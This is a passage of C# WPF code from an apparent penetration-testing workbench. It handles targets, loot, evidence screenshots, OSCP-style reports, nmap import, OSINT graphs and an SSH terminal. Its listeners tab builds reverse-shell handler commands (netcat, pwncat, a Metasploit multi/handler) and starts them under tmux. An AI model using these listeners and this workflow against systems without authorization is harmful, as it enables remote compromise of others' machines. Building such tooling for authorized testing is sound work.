        catch (Exception ex) { AppendOutput("[targets] " + ex.Message); }
    }

    private void ApplyActiveTarget(string? address)
    {
        _activeTarget = address;
        TargetBadge.Text = "target: " + (string.IsNullOrWhiteSpace(address) ? "none" : address);
        _formBuilder.DefaultTarget = address;
        if (!string.IsNullOrWhiteSpace(address) && string.IsNullOrWhiteSpace(PlRhost.Text))
        { PlRhost.Text = address; RenderPayload(); }
    }

    private async void TgtAdd_Click(object sender, RoutedEventArgs e)
    {
        if (_targetRepo is null) { MessageBox.Show("Connect SQL first."); return; }
        var addr = TgtNewAddr.Text.Trim();
        if (addr.Length == 0) { return; }
        var name = TgtNewName.Text.Trim();
        await _targetRepo.CreateAsync(name.Length == 0 ? null : name, addr);
        TgtNewAddr.Clear(); TgtNewName.Clear();
        await LoadTargetsAsync();
    }

    private async void TgtSetActive_Click(object sender, RoutedEventArgs e)
    {
        if (_targetRepo is null || TgtGrid.SelectedItem is not TargetRow t) return;
        await _targetRepo.SetActiveAsync(t.Id);
        await LoadTargetsAsync();
    }

    private async void TgtDelete_Click(object sender, RoutedEventArgs e)
    {
        if (_targetRepo is null || TgtGrid.SelectedItem is not TargetRow t) return;
        if (MessageBox.Show($"Delete target '{t.Address}' and its notes/loot?", "Confirm",
            MessageBoxButton.YesNo, MessageBoxImage.Warning) != MessageBoxResult.Yes) return;
        await _targetRepo.DeleteAsync(t.Id);
        await LoadTargetsAsync();
    }

    private async void TgtGrid_SelectionChanged(object sender, SelectionChangedEventArgs e)
    {
        if (TgtGrid.SelectedItem is not TargetRow t) return;
        TgtTitle.Text = t.Display;
        TgtOs.Text = t.Os ?? ""; TgtTags.Text = t.Tags ?? ""; TgtNotes.Text = t.Notes ?? "";
        if (_targetRepo is not null)
        {
            try { LootGrid.ItemsSource = await _targetRepo.ListLootAsync(t.Id); } catch { }
            if (_jobRepo is not null)
            {
                try
                {
                    var f = await _jobRepo.GetFindingsByTargetAsync(t.Address);
                    var by = f.GroupBy(x => x.Severity).ToDictionary(g => g.Key, g => g.Count());
                    TgtSummary.Text = $"{f.Count} findings — " + string.Join(", ",
                        new[] { Severity.Critical, Severity.High, Severity.Medium, Severity.Low, Severity.Info }
                        .Where(s => by.ContainsKey(s)).Select(s => $"{by[s]} {s}"));
                }
                catch { TgtSummary.Text = ""; }
            }
        }
    }

    private async void TgtSaveNotes_Click(object sender, RoutedEventArgs e)
    {
        if (_targetRepo is null || TgtGrid.SelectedItem is not TargetRow t) return;
        await _targetRepo.UpdateNotesAsync(t.Id, TgtNotes.Text);
        t.Notes = TgtNotes.Text;
        TgtSummary.Text = "notes saved.";
    }

    private async void TgtSaveMeta_Click(object sender, RoutedEventArgs e)
    {
        if (_targetRepo is null || TgtGrid.SelectedItem is not TargetRow t) return;
        await _targetRepo.UpdateMetaAsync(t.Id, TgtOs.Text.Trim(), TgtTags.Text.Trim());
        await LoadTargetsAsync();
    }

    private async void LootAdd_Click(object sender, RoutedEventArgs e)
    {
        if (_targetRepo is null || TgtGrid.SelectedItem is not TargetRow t) { return; }
        if (string.IsNullOrWhiteSpace(LootValue.Text)) return;
        var type = (LootType.SelectedItem as ComboBoxItem)?.Content?.ToString() ?? "note";
        await _targetRepo.AddLootAsync(t.Id, type, LootValue.Text.Trim(),
            string.IsNullOrWhiteSpace(LootNote.Text) ? null : LootNote.Text.Trim());
        LootValue.Clear(); LootNote.Clear();
        LootGrid.ItemsSource = await _targetRepo.ListLootAsync(t.Id);
    }

    private async void LootRemove_Click(object sender, RoutedEventArgs e)
    {
        if (_targetRepo is null || LootGrid.SelectedItem is not LootRow l) return;
        await _targetRepo.DeleteLootAsync(l.Id);
        if (TgtGrid.SelectedItem is TargetRow t) LootGrid.ItemsSource = await _targetRepo.ListLootAsync(t.Id);
    }

    private string EvidenceDir(int targetId) => Path.Combine(_repoRoot, "reports", "evidence", targetId.ToString());

    private async void TgtCapture_Click(object sender, RoutedEventArgs e)
    {
        if (_targetRepo is null || TgtGrid.SelectedItem is not TargetRow t) { MessageBox.Show("Select a target."); return; }
        try
        {
            var cap = Prompt.Show(this, "Evidence caption", "Caption for this screenshot:", "proof / local.txt");
            if (cap is null) return;
            // hide our window briefly so it isn't in the shot
            WindowState = WindowState.Minimized;
            await Task.Delay(500);
            var path = EvidenceService.CaptureScreen(EvidenceDir(t.Id));
            WindowState = WindowState.Normal;
            await _targetRepo.AddEvidenceAsync(t.Id, cap, path);
            TgtSummary.Text = $"captured evidence ({(await _targetRepo.ListEvidenceAsync(t.Id)).Count} total)";
        }
        catch (Exception ex) { WindowState = WindowState.Normal; MessageBox.Show("Capture failed: " + ex.Message); }
    }

    private async void TgtAddImage_Click(object sender, RoutedEventArgs e)
    {
        if (_targetRepo is null || TgtGrid.SelectedItem is not TargetRow t) { MessageBox.Show("Select a target."); return; }
        var dlg = new Microsoft.Win32.OpenFileDialog { Filter = "Images (*.png;*.jpg;*.jpeg;*.gif)|*.png;*.jpg;*.jpeg;*.gif" };
        if (dlg.ShowDialog() != true) return;
        var cap = Prompt.Show(this, "Evidence caption", "Caption for this image:", Path.GetFileNameWithoutExtension(dlg.FileName));
        if (cap is null) return;
        try
        {
            var path = EvidenceService.Import(dlg.FileName, EvidenceDir(t.Id));
            await _targetRepo.AddEvidenceAsync(t.Id, cap, path);
            TgtSummary.Text = $"added evidence ({(await _targetRepo.ListEvidenceAsync(t.Id)).Count} total)";
        }
        catch (Exception ex) { MessageBox.Show("Add image failed: " + ex.Message); }
    }

    private async void OscpReport_Click(object sender, RoutedEventArgs e) => await OscpReport(false);
    private async void OscpReportPdf_Click(object sender, RoutedEventArgs e) => await OscpReport(true);
    private async void OscpReportDoc_Click(object sender, RoutedEventArgs e) => await OscpReport(false, true);

    private async Task OscpReport(bool pdf, bool doc = false)
    {
        if (_targetRepo is null || _jobRepo is null) { MessageBox.Show("Connect SQL first."); return; }
        var targets = await _targetRepo.ListAsync();
        if (targets.Count == 0) { MessageBox.Show("Add some targets first."); return; }

        var author = Prompt.Show(this, "OSCP Report", "Report author / operator name:",
            string.IsNullOrWhiteSpace(_cfg.OperatorName) ? "" : _cfg.OperatorName);
        if (author is null) return;   // cancelled
        _cfg.OperatorName = author; try { _cfg.Save(); } catch { }

        try
        {
            var hosts = new List<OscpReportGenerator.HostData>();
            foreach (var t in targets)
            {
                var ev = new List<(string, string)>();
                foreach (var row in await _targetRepo.ListEvidenceAsync(t.Id))
                    if (!string.IsNullOrEmpty(row.Path) && File.Exists(row.Path))
                        try { ev.Add((row.Caption ?? "", EvidenceService.ToDataUri(row.Path))); } catch { }
                hosts.Add(new OscpReportGenerator.HostData
                {
                    Address = t.Address, Name = t.Name, Os = t.Os, Notes = t.Notes,
                    Findings = await _jobRepo.GetFindingsByTargetAsync(t.Address),
                    Loot = await _targetRepo.ListLootAsync(t.Id),
                    Evidence = ev
                });
            }
            var outDir = Path.Combine(_repoRoot, "reports", "out");
            if (doc)
            {
                var docPath = DocxReportGenerator.Build(author, "Penetration Test Report", hosts, outDir);
                System.Diagnostics.Process.Start(new System.Diagnostics.ProcessStartInfo(docPath) { UseShellExecute = true });
                TgtSummary.Text = "OSCP Word (.docx): " + docPath;
                return;
            }
            var html = OscpReportGenerator.Build(author, "Penetration Test Report", hosts, outDir);
            if (pdf) { var p = await PdfExporter.ToPdfAsync(html); System.Diagnostics.Process.Start(new System.Diagnostics.ProcessStartInfo(p) { UseShellExecute = true }); TgtSummary.Text = "OSCP PDF: " + p; }
            else { System.Diagnostics.Process.Start(new System.Diagnostics.ProcessStartInfo(html) { UseShellExecute = true }); TgtSummary.Text = "OSCP report: " + html; }
        }
        catch (Exception ex) { MessageBox.Show("OSCP report failed: " + ex.Message); }
    }

    private async void TgtReport_Click(object sender, RoutedEventArgs e) => await TargetReport(false);
    private async void TgtReportPdf_Click(object sender, RoutedEventArgs e) => await TargetReport(true);

    private async Task TargetReport(bool pdf)
    {
        if (_jobRepo is null || TgtGrid.SelectedItem is not TargetRow t) { return; }
        TgtSummary.Text = "building report…";
        try
        {
            var findings = await _jobRepo.GetFindingsByTargetAsync(t.Address);
            // prepend a Notes finding so the writeup travels with the report
            if (!string.IsNullOrWhiteSpace(t.Notes))
                findings.Insert(0, new Finding { Title = "Engagement notes", Severity = Severity.Info,
                    Category = "Notes", Target = t.Address, Description = t.Notes });
            var outDir = Path.Combine(_repoRoot, "reports", "out");
            var html = ReportGenerator.Build($"Target {t.Address}", t.Address, "workspace", findings, outDir);
            if (pdf) { var p = await PdfExporter.ToPdfAsync(html); TgtSummary.Text = "PDF: " + p; System.Diagnostics.Process.Start(new System.Diagnostics.ProcessStartInfo(p) { UseShellExecute = true }); }
            else { TgtSummary.Text = "HTML: " + html; System.Diagnostics.Process.Start(new System.Diagnostics.ProcessStartInfo(html) { UseShellExecute = true }); }
        }
        catch (Exception ex) { TgtSummary.Text = "report failed: " + ex.Message; }
    }

    // ---------------- CROSS-TARGET LOOT SEARCH ----------------

    private async void LootSearch_Click(object sender, RoutedEventArgs e)
    {
        if (_targetRepo is null) return;
        var term = LootSearch.Text.Trim();
        if (term.Length == 0) return;
        try
        {
            var rows = await _targetRepo.SearchLootAsync(term);
            LootGrid.ItemsSource = rows;
            TgtSummary.Text = $"loot search '{term}': {rows.Count} match(es) across all targets";
        }
        catch (Exception ex) { TgtSummary.Text = "search failed: " + ex.Message; }
    }

    private async void LootSearchClear_Click(object sender, RoutedEventArgs e)
    {
        LootSearch.Text = "";
        if (_targetRepo is not null && TgtGrid.SelectedItem is TargetRow sel)
            LootGrid.ItemsSource = await _targetRepo.ListLootAsync(sel.Id);
        else LootGrid.ItemsSource = null;
    }

    // ---------------- ENGAGEMENT EXPORT / IMPORT ----------------

    private async void EngagementExport_Click(object sender, RoutedEventArgs e)
    {
        if (_targetRepo is null || _jobRepo is null) { MessageBox.Show("Connect SQL first."); return; }
        var dlg = new Microsoft.Win32.SaveFileDialog
        {
            Title = "Export engagement",
            FileName = $"engagement-{DateTime.Now:yyyyMMdd-HHmm}.json",
            Filter = "Engagement bundle (*.json)|*.json"
        };
        if (dlg.ShowDialog() != true) return;
        try
        {
            TgtSummary.Text = "exporting…";
            var json = await EngagementIO.ExportAsync(_targetRepo, _jobRepo, _cfg.OperatorName);
            await File.WriteAllTextAsync(dlg.FileName, json);
            TgtSummary.Text = "engagement exported: " + dlg.FileName;
        }
        catch (Exception ex) { MessageBox.Show("Export failed: " + ex.Message); }
    }

    private async void EngagementImport_Click(object sender, RoutedEventArgs e)
    {
        if (_targetRepo is null || _jobRepo is null) { MessageBox.Show("Connect SQL first."); return; }
        var dlg = new Microsoft.Win32.OpenFileDialog { Title = "Import engagement", Filter = "Engagement bundle (*.json)|*.json|All files (*.*)|*.*" };
        if (dlg.ShowDialog() != true) return;
        if (MessageBox.Show("Import will ADD the bundle's targets, loot, evidence and findings to this database (existing data is kept). Continue?",
                "Import engagement", MessageBoxButton.YesNo) != MessageBoxResult.Yes) return;
        try
        {
            TgtSummary.Text = "importing…";
            var json = await File.ReadAllTextAsync(dlg.FileName);
            var evDir = Path.Combine(_repoRoot, "reports", "evidence", "imported");
            var (nt, nf, ne) = await EngagementIO.ImportAsync(json, _targetRepo, _jobRepo, evDir);
            await LoadTargetsAsync();
            TgtSummary.Text = $"imported {nt} target(s), {nf} finding(s), {ne} image(s)";
            _notifier.Notify("Engagement imported", $"{nt} targets, {nf} findings");
        }
        catch (Exception ex) { MessageBox.Show("Import failed: " + ex.Message); }
    }

    // ---------------- SCAN DIFF (History) ----------------

    private async void HistDiff_Click(object sender, RoutedEventArgs e)
    {
        if (_jobRepo is null) return;
        var sel = HistGrid.SelectedItems.OfType<JobRow>().OrderBy(j => j.Id).ToList();
        if (sel.Count != 2) { HistStatus.Text = "Select exactly two jobs (Ctrl+click) to diff."; return; }
        try
        {
            HistStatus.Text = "diffing…";
            var a = await _jobRepo.GetFindingsAsync(new[] { sel[0].Id });
            var b = await _jobRepo.GetFindingsAsync(new[] { sel[1].Id });
            var labelA = $"job {sel[0].Id} · {sel[0].ToolId} · {sel[0].Target}";
            var labelB = $"job {sel[1].Id} · {sel[1].ToolId} · {sel[1].Target}";
            var html = ScanDiff.BuildHtml(labelA, a, labelB, b);
            var outPath = Path.Combine(Path.GetTempPath(), $"rangeforge-diff-{sel[0].Id}-{sel[1].Id}.html");
            await File.WriteAllTextAsync(outPath, html);
            System.Diagnostics.Process.Start(new System.Diagnostics.ProcessStartInfo(outPath) { UseShellExecute = true });
            HistStatus.Text = $"diff opened ({a.Count} vs {b.Count} findings)";
        }
        catch (Exception ex) { HistStatus.Text = "diff failed: " + ex.Message; }
    }

    // ---------------- NMAP / MASSCAN XML IMPORT ----------------

    private async void HistImportNmap_Click(object sender, RoutedEventArgs e)
    {
        if (_jobRepo is null) { MessageBox.Show("Connect SQL first."); return; }
        var dlg = new Microsoft.Win32.OpenFileDialog { Title = "Import nmap / masscan XML", Filter = "XML (*.xml)|*.xml|All files (*.*)|*.*" };
        if (dlg.ShowDialog() != true) return;
        try
        {
            HistStatus.Text = "parsing…";
            var xml = await File.ReadAllTextAsync(dlg.FileName);
            var res = NmapImporter.Parse(xml);
            if (res.Findings.Count == 0 && res.Hosts.Count == 0) { HistStatus.Text = "No open ports / hosts found in file."; return; }

            var jobId = await _jobRepo.CreateAsync("nmap-import", "import", null,
                res.Hosts.Count == 1 ? res.Hosts[0] : $"{res.Hosts.Count} hosts", null, "imported: " + Path.GetFileName(dlg.FileName));
            var run = new ToolRun { JobId = jobId, ToolId = "nmap-import", ExitCode = 0 };
            run.Findings.AddRange(res.Findings);
            await _jobRepo.CompleteAsync(run, "imported");

            int newTargets = 0;
            if (_targetRepo is not null)
            {
                var existing = (await _targetRepo.ListAsync()).Select(t => t.Address).ToHashSet(StringComparer.OrdinalIgnoreCase);
                foreach (var h in res.Hosts)
                    if (existing.Add(h)) { await _targetRepo.CreateAsync(null, h); newTargets++; }
                await LoadTargetsAsync();
            }
            await LoadHistoryAsync();
            await LoadDashboardAsync();
            HistStatus.Text = $"imported {res.Findings.Count} open-port finding(s) across {res.Hosts.Count} host(s); +{newTargets} new target(s)";
            _notifier.Notify("Nmap import complete", $"{res.Findings.Count} ports, {res.Hosts.Count} hosts");
        }
        catch (Exception ex) { HistStatus.Text = "import failed: " + ex.Message; MessageBox.Show("Import failed: " + ex.Message); }
    }

    // ---------------- WORDLIST FETCH (SecLists) ----------------

    private async void WlFetch_Click(object sender, RoutedEventArgs e)
    {
        if (_wordlistRepo is null) { MessageBox.Show("Connect SQL first."); return; }
        var names = string.Join("\n", WordlistFetcher.Catalog.Select(c => $"  • {c.Name} — {c.Category}"));
        if (MessageBox.Show($"Download these common SecLists wordlists into SQL (skips any already present)?\n\n{names}",
                "Fetch SecLists", MessageBoxButton.OKCancel) != MessageBoxResult.OK) return;
        try
        {
            var have = (await _wordlistRepo.ListAsync()).Select(w => w.Name).ToHashSet(StringComparer.OrdinalIgnoreCase);
            int ok = 0, skip = 0, fail = 0;
            foreach (var entry in WordlistFetcher.Catalog)
            {
                if (have.Contains(entry.Name)) { skip++; continue; }
                WlStatus.Text = $"fetching {entry.Name}…";
                await System.Windows.Threading.Dispatcher.Yield();
                try
                {
                    var content = await WordlistFetcher.FetchAsync(entry);
                    await _wordlistRepo.ImportAsync(entry.Name, entry.Url, content);
                    ok++;
                }
                catch { fail++; }
            }
            await LoadWordlistsAsync();
            WlStatus.Text = $"fetched {ok}, skipped {skip} (present){(fail > 0 ? $", {fail} failed" : "")}";
        }
        catch (Exception ex) { WlStatus.Text = "fetch failed: " + ex.Message; }
    }

    // ---------------- OSINT visualization ----------------

    private async void OsintRefresh_Click(object sender, RoutedEventArgs e)
    {
        if (_jobRepo is null) { OsintStatus.Text = "Connect SQL first."; return; }
        try
        {
            var f = await _jobRepo.GetOsintFindingsAsync();
            var geo = f.Count(x => (x.Description ?? "").Contains(", ") && System.Text.RegularExpressions.Regex.IsMatch(x.Description ?? "", @"\(-?\d+\.\d+,\s*-?\d+\.\d+\)"));
            OsintStatus.Text = $"{f.Count} OSINT finding(s) collected · {geo} geolocated.";
        }
        catch (Exception ex) { OsintStatus.Text = "error: " + ex.Message; }
    }

    private async Task<List<Finding>?> LoadOsintAsync()
    {
        if (_jobRepo is null) { MessageBox.Show("Connect SQL first."); return null; }
        var findings = await _jobRepo.GetOsintFindingsAsync();
        if (findings.Count == 0) { OsintStatus.Text = "No OSINT findings yet — run some OSINT tools from the Run tab first."; return null; }
        return findings;
    }

    private async void OsintGraph_Click(object sender, RoutedEventArgs e)
    {
        try
        {
            OsintStatus.Text = "building entity graph…";
            var findings = await LoadOsintAsync(); if (findings is null) return;
            var (n, ed, html) = OsintGraph.Build(findings, "RangeForge OSINT — Entity Graph");
            var path = await WriteOsintHtml(html, "osint-graph");
            OpenInBrowser(path);
            OsintStatus.Text = $"entity graph: {n} entities, {ed} link(s) → {path}";
        }
        catch (Exception ex) { OsintStatus.Text = "graph failed: " + ex.Message; }
    }

    private async void OsintMap_Click(object sender, RoutedEventArgs e)
    {
        try
        {
            OsintStatus.Text = "building GeoIP map…";
            var findings = await LoadOsintAsync(); if (findings is null) return;
            var (count, html) = GeoIpMap.Build(findings, "RangeForge OSINT — GeoIP Map");
            if (count == 0) { OsintStatus.Text = "No geolocated findings — run IP Intelligence or GeoIP Batch first."; return; }
            var path = await WriteOsintHtml(html, "osint-map");
            OpenInBrowser(path);
            OsintStatus.Text = $"GeoIP map: {count} located host(s) → {path}";
        }
        catch (Exception ex) { OsintStatus.Text = "map failed: " + ex.Message; }
    }

    private async void OsintMaltego_Click(object sender, RoutedEventArgs e)
    {
        try
        {
            var findings = await LoadOsintAsync(); if (findings is null) return;
            var csv = OsintGraph.ToMaltegoCsv(findings);
            var dlg = new Microsoft.Win32.SaveFileDialog
            {
                Title = "Export Maltego entities",
                FileName = $"maltego-entities-{DateTime.Now:yyyyMMdd-HHmm}.csv",
                Filter = "CSV (*.csv)|*.csv"
            };
            if (dlg.ShowDialog() != true) return;
            await File.WriteAllTextAsync(dlg.FileName, csv);
            OsintStatus.Text = "Maltego CSV exported: " + dlg.FileName + "  (import in Maltego CE via Import ▸ Table)";
        }
        catch (Exception ex) { OsintStatus.Text = "export failed: " + ex.Message; }
    }

    private async Task<string> WriteOsintHtml(string html, string prefix)
    {
        var outDir = Path.Combine(_repoRoot, "reports", "out");
        Directory.CreateDirectory(outDir);
        var path = Path.Combine(outDir, $"{prefix}-{DateTime.Now:yyyyMMdd-HHmmss}.html");
        await File.WriteAllTextAsync(path, html);
        return path;
    }

    private static void OpenInBrowser(string path)
        => System.Diagnostics.Process.Start(new System.Diagnostics.ProcessStartInfo(path) { UseShellExecute = true });

    // ---------------- KALI TOOLKIT (guided terminal) ----------------

    private void GuidedTool_Changed(object sender, SelectionChangedEventArgs e)
    {
        if (GuidedToolCombo.SelectedItem is GuidedTool t) BuildGuidedDoc(t);
    }

    private void BuildGuidedDoc(GuidedTool t)
    {
        GuidedDocPanel.Children.Clear();

        void Text(string s, double size, bool bold, Brush brush, Thickness margin)
            => GuidedDocPanel.Children.Add(new TextBlock
            {
                Text = s, FontSize = size, TextWrapping = TextWrapping.Wrap, Margin = margin,
                FontWeight = bold ? FontWeights.Bold : FontWeights.Normal, Foreground = brush
            });

        var ink = (Brush)FindResource("Muted");
        var white = new SolidColorBrush(Color.FromRgb(0xF1, 0xF5, 0xFB));

        Text(t.Name, 16, true, white, new Thickness(0, 0, 0, 4));
        Text(t.Blurb, 12.5, false, ink, new Thickness(0, 0, 0, 8));

        // install check
        AddCmdButton("Check if installed:  " + t.InstallCheck, t.InstallCheck);
        Text(t.InstallHint, 11.5, false, ink, new Thickness(0, 2, 0, 10));

        foreach (var sec in t.Sections)
        {
            Text(sec.Heading, 13.5, true, white, new Thickness(0, 8, 0, 2));
            Text(sec.Body, 12, false, ink, new Thickness(0, 0, 0, 4));
            foreach (var cmd in sec.Commands) AddCmdButton(cmd.Command, cmd.Command);
        }

        Text("Click a command to load it into the terminal, then press Enter to run it. " +
             "You stay in control — RangeForge only guides. Authorized/lab targets only.",
             11, false, ink, new Thickness(0, 12, 0, 0));
    }

    private void AddCmdButton(string label, string command)
    {
        var btn = new Button
        {
            Content = label,
            Tag = command,
            FontFamily = new FontFamily("Consolas"),
            FontSize = 12,
            Foreground = new SolidColorBrush(Color.FromRgb(0x9C, 0xD3, 0xA6)),
            Background = new SolidColorBrush(Color.FromRgb(0x10, 0x18, 0x24)),
            BorderBrush = new SolidColorBrush(Color.FromRgb(0x2C, 0x34, 0x44)),
            HorizontalContentAlignment = HorizontalAlignment.Left,
            Padding = new Thickness(8, 5, 8, 5),
            Margin = new Thickness(0, 2, 0, 2),
            Cursor = System.Windows.Input.Cursors.Hand,
            ToolTip = "Load into the terminal input"
        };
        btn.Click += GuidedCmd_Click;
        GuidedDocPanel.Children.Add(btn);
    }

    private void GuidedCmd_Click(object sender, RoutedEventArgs e)
    {
        if (sender is Button b && b.Tag is string cmd)
        {
            TermInput.Text = cmd;
            TermInput.CaretIndex = cmd.Length;
            TermInput.Focus();
        }
    }

    private async void TermConnect_Click(object sender, RoutedEventArgs e)
    {
        var hostName = TermHostCombo.SelectedItem as string;
        if (hostName is null) { TermStatus.Text = "Add an SSH host in Settings first."; return; }
        var h = _cfg.FindHost(hostName);
        if (h is null) { TermStatus.Text = "Host not found."; return; }

        _term?.Dispose();
        ResetTerm();
        var settings = new RangeForge.Execution.SshSettings
        {
            Host = h.Host, Port = h.Port, Username = h.Username,
            Password = h.AuthMethod == "password" ? h.Password : null,
            PrivateKeyPath = h.AuthMethod == "key" ? h.PrivateKeyPath : null,
            PrivateKeyPassphrase = h.KeyPassphrase
        };
        _term = new RangeForge.Execution.SshShellSession(settings);
        _term.Output += OnTermOutput;
        _term.Closed += OnTermClosed;
        TermStatus.Text = $"connecting to {hostName}…";
        try
        {
            await _term.ConnectAsync();
            TermStatus.Text = $"connected: {h.Username}@{h.Host}";
            TermInput.Focus();
        }
        catch (Exception ex) { TermStatus.Text = "connect failed: " + ex.Message; _term?.Dispose(); _term = null; }
    }

    private void OnTermOutput(string data)
        => Dispatcher.BeginInvoke(() => AppendTerm(data));

    /// <summary>
    /// Minimal single-line terminal emulator: interprets the CR/backspace/erase/cursor-move sequences
    /// that interactive shells (zsh + syntax highlighting) use to redraw the current line, so the
    /// console shows the final drawn line instead of accumulating each redraw.
    /// </summary>
    private void AppendTerm(string raw)
    {
        int i = 0, n = raw.Length;
        while (i < n)
        {
            char c = raw[i];
            if (c == '\x1B')
            {
                if (i + 1 < n && raw[i + 1] == '[')          // CSI ... final-byte
                {
                    int j = i + 2;
                    while (j < n && "0123456789;?=".IndexOf(raw[j]) >= 0) j++;   // parameters
                    while (j < n && raw[j] >= ' ' && raw[j] <= '/') j++;         // intermediates
                    if (j < n) { HandleCsi(raw.Substring(i + 2, j - (i + 2)), raw[j]); i = j + 1; } else i = n;
                    continue;
                }
                if (i + 1 < n && raw[i + 1] == ']')          // OSC ... BEL/ST  (window title etc.)
                {
                    int j = i + 2;
                    while (j < n && raw[j] != '\a' && raw[j] != '\x1B') j++;
                    if (j < n && raw[j] == '\x1B') j++;
                    i = j + 1; continue;
                }
                i += 2; continue;                             // ESC + one byte
            }
            switch (c)
            {
                case '\n': CommitTermLine(); break;
                case '\r': _termCol = 0; break;
                case '\b': if (_termCol > 0) _termCol--; break;
                case '\a': break;
                case '\t': do { PutTermChar(' '); } while (_termCol % 8 != 0); break;
                default: if (c >= ' ') PutTermChar(c); break;
            }
            i++;
        }
        RenderTermLine();
    }

    private void HandleCsi(string prms, char final)
    {
        int P(int def) { var p = prms.Split(';')[0].TrimStart('?', '='); return int.TryParse(p, out var v) ? v : def; }
        switch (final)
        {
            case 'K':                                          // erase in line
                int m = P(0);
                if (m == 0) { if (_termCol < _termLine.Length) _termLine.Length = _termCol; }
                else if (m == 2) { _termLine.Clear(); _termCol = 0; }
                else if (m == 1) { for (int k = 0; k < _termCol && k < _termLine.Length; k++) _termLine[k] = ' '; }
                break;
            case 'G': _termCol = Math.Max(0, P(1) - 1); break;                 // cursor to column
            case 'C': _termCol += P(1); break;                                 // cursor forward
            case 'D': _termCol = Math.Max(0, _termCol - P(1)); break;          // cursor back
            case 'P': { int d = P(1); if (_termCol < _termLine.Length) _termLine.Remove(_termCol, Math.Min(d, _termLine.Length - _termCol)); } break;
            case 'H': case 'f': { var ps = prms.Split(';'); int col = ps.Length > 1 && int.TryParse(ps[1], out var cc) ? cc : 1; _termCol = Math.Max(0, col - 1); } break;
            // 'm' (colours), 'J', 'h'/'l' (mode set/reset e.g. bracketed paste), etc.: ignored
        }
    }

    private void PutTermChar(char c)
    {
        while (_termLine.Length < _termCol) _termLine.Append(' ');   // pad if the cursor moved past the end
        if (_termCol < _termLine.Length) _termLine[_termCol] = c;
        else _termLine.Append(c);
        _termCol++;
    }

    /// <summary>Replace the in-progress line shown at the tail of the console with the current buffer.</summary>
    private void RenderTermLine()
    {
        var line = _termLine.ToString();
        int baseLen = Math.Max(0, TermOutput.Text.Length - _termShown);
        TermOutput.Select(baseLen, _termShown);
        TermOutput.SelectedText = line;
        _termShown = line.Length;
        TermOutput.CaretIndex = TermOutput.Text.Length;
        TermOutput.ScrollToEnd();
    }

    private void CommitTermLine()
    {
        RenderTermLine();
        TermOutput.AppendText("\n");
        _termLine.Clear(); _termCol = 0; _termShown = 0;
        if (TermOutput.Text.Length > 500_000) TermOutput.Text = TermOutput.Text[^400_000..];
    }

    private void ResetTerm()
    {
        TermOutput.Clear();
        _termLine.Clear(); _termCol = 0; _termShown = 0;
    }

    private void OnTermClosed(string reason)
        => Dispatcher.BeginInvoke(() => TermStatus.Text = "disconnected: " + reason);

    private void TermSend_Click(object sender, RoutedEventArgs e)
    {
        if (_term?.Connected != true) { TermStatus.Text = "Not connected — click Connect."; return; }
        _term.SendLine(TermInput.Text);   // the PTY echoes the line back, so we don't echo it ourselves
        TermInput.Clear();
    }

    private void TermInput_KeyDown(object sender, System.Windows.Input.KeyEventArgs e)
    {
        if (e.Key == System.Windows.Input.Key.Enter) { e.Handled = true; TermSend_Click(sender, e); }
    }

    private void TermCtrlC_Click(object sender, RoutedEventArgs e) => _term?.SendCtrlC();
    private void TermClear_Click(object sender, RoutedEventArgs e) => ResetTerm();
    private void TermDisconnect_Click(object sender, RoutedEventArgs e)
    {
        _term?.Dispose(); _term = null; TermStatus.Text = "disconnected.";
    }


    // ---------------- LISTENERS tab ----------------

    public sealed class ListenerRow
    {
        public string Name { get; set; } = "";
        public string Port { get; set; } = "";
        public string Type { get; set; } = "-";
        public string Status { get; set; } = "waiting";
    }

    private readonly ObservableCollection<ListenerRow> _listeners = new();
    private System.Windows.Threading.DispatcherTimer? _lsnTimer;

    private void EnsureListenerTimer()
    {
        if (_lsnTimer is not null) return;
        _lsnTimer = new System.Windows.Threading.DispatcherTimer { Interval = TimeSpan.FromSeconds(7) };
        _lsnTimer.Tick += async (_, _) => { if (_listeners.Count > 0) await RefreshListeners(); };
        _lsnTimer.Start();
    }

    private static string ListenerCmd(string type, string port) => type switch
    {
        "rlwrap nc" => $"rlwrap -cAr nc -lvnp {port}",
        "pwncat" => $"pwncat-cs -lp {port}",
        "msf multi/handler" => $"msfconsole -q -x \"use multi/handler;set payload generic/shell_reverse_tcp;set LHOST 0.0.0.0;set LPORT {port};run\"",
        _ => $"nc -lvnp {port}",
    };

    private async void LsnStart_Click(object sender, RoutedEventArgs e)
    {
        if (LsnHost.SelectedItem is not string name || _cfg.FindHost(name) is not { } h)
        { LsnStatus.Text = "Select an SSH host."; return; }
        var port = LsnPort.Text.Trim();
        if (!int.TryParse(port, out _)) { LsnStatus.Text = "Bad port."; return; }
        var type = (LsnType.SelectedItem as ComboBoxItem)?.Content?.ToString() ?? "nc";
        var inner = ListenerCmd(type, port).Replace("'", "'\\''");
        var cmd = $"tmux new-session -d -s rf_{port} '{inner}' 2>&1; tmux ls 2>/dev/null | grep -c '^rf_{port}:'";
        try
        {
            var exec = ExecutorFactory.Build(h);
            var r = await exec.RunAsync(cmd);
            if (r.StdOut.Contains("command not found") || r.StdOut.Contains("no server running") && !r.StdOut.TrimEnd().EndsWith("1"))
            { LsnStatus.Text = "Failed (is tmux installed on the host?): " + r.StdOut.Trim(); }
            if (r.StdOut.Contains("duplicate session")) { LsnStatus.Text = $"rf_{port} already exists."; }
            else LsnStatus.Text = $"started rf_{port} ({type}) on {name}";
            await RefreshListeners();
            EnsureListenerTimer();
        }
        catch (Exception ex) { LsnStatus.Text = "start failed: " + ex.Message; }
    }

    private async void LsnRefresh_Click(object sender, RoutedEventArgs e) => await RefreshListeners();

    private async Task RefreshListeners()
    {
        if (LsnHost.SelectedItem is not string name || _cfg.FindHost(name) is not { } h) return;
        try
        {
            var exec = ExecutorFactory.Build(h);
            var cmd = "for s in $(tmux ls 2>/dev/null | grep '^rf_' | cut -d: -f1); do p=${s#rf_}; " +
                      "c=$(ss -tn 2>/dev/null | grep \":$p\" | grep -c ESTAB); echo \"$s|$p|$c\"; done";
            var r = await exec.RunAsync(cmd);
            var seen = new HashSet<string>();
            foreach (var line in r.StdOut.Split('\n'))
            {
                var parts = line.Trim().Split('|');
                if (parts.Length != 3) continue;
                seen.Add(parts[0]);
                var row = _listeners.FirstOrDefault(x => x.Name == parts[0]);
                if (row is null) { row = new ListenerRow { Name = parts[0], Port = parts[1] }; _listeners.Add(row); }
                var wasConnected = row.Status.Contains("CONNECTED");
                row.Status = parts[2] != "0" ? "★ CONNECTED" : "waiting";
                if (!wasConnected && row.Status.Contains("CONNECTED"))
                    _notifier.Notify("Listener connected", $"{row.Name} on port {row.Port} has an active session", warning: true);
            }
